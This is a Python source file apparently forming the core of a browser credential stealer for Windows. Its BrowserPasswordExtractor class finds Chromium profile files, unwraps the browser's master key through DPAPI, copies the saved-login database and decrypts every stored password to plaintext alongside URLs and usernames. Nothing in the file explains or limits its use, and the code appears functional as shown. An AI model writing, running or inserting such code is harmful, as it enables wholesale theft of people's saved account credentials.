from typing import Any
from Crypto.Cipher import AES
from datetime import datetime, timedelta
import win32crypt
import shutil
import base64
import sqlite3
import json
import os

__all__ = ['BrowserPasswordExtractor']

class BrowserPasswordExtractor:
    __PATH_CONSTANTS = os.path.join(
        os.environ["USERPROFILE"], "AppData", "Local", "%s", "%s", "User Data", "%s"
    )

    def __init__(self) -> None:
        pass

    def getLocalPath(self, browser_state: tuple[str, str]) -> tuple[str, str]:
        relative_path = os.path.join("default", "Login Data")
        return self.__PATH_CONSTANTS % (
            *browser_state,
            "Local State",
        ), self.__PATH_CONSTANTS % (*browser_state, relative_path)

    def getChromeDatetime(self, chromedate: int) -> datetime:
        return datetime(1601, 1, 1) + timedelta(microseconds=chromedate)

    def getEncryptionKey(self, localstate: str) -> str:
        with open(localstate, "r", encoding="utf-8") as file:
            state_data = file.read()
            state_data = json.loads(state_data)
        key = base64.b64decode(state_data["os_crypt"]["encrypted_key"])[5:]
        return win32crypt.CryptUnprotectData(key, None, None, None, 0)[1]

    def decryptPassword(self, password: str, key: str) -> str:
        try:
            iv = password[3:15]
            password = password[15:]

            cipher = AES.new(key, AES.MODE_GCM, iv)
            return cipher.decrypt(password)[:-16].decode()
        except:
            try:
                return str(
                    win32crypt.CryptUnprotectData(password, None, None, None, 0)[1]
                )
            except:
                return ""

    def __call__(self, localstate: str, localdata: str) -> list[dict[str, str]]:
        key = self.getEncryptionKey(localstate)
        filename = "PasswordDB.db"

        shutil.copy(localdata, filename)

        db = sqlite3.connect(filename)
        cursor = db.cursor()

        cursor.execute(
            "select origin_url, action_url, username_value, password_value, date_created, date_last_used from logins order by date_created"
        )

        output = []
        for row in cursor.fetchall():
            temp_obj: dict[str, str] = {}
            origin_url = row[0]
            action_url = row[1]
            username = row[2]
            password = self.decryptPassword(row[3], key)
            date_created = row[4]
            date_last_used = row[5]

            if username or password:
                temp_obj["origin_url"] = origin_url
                temp_obj["action_url"] = action_url
                temp_obj["username"] = username
                temp_obj["password"] = password
            else:
                continue

            if date_created != 86400000000 and date_created:
                temp_obj["date_created"] = str(self.getChromeDatetime(date_created))
            if date_last_used != 86400000000 and date_last_used:
                temp_obj["date_last_used"] = str(self.getChromeDatetime(date_last_used))
            output.append(temp_obj)
        cursor.close()
        db.close()

        try:
            os.remove(filename)
        except:
            ...
        return output
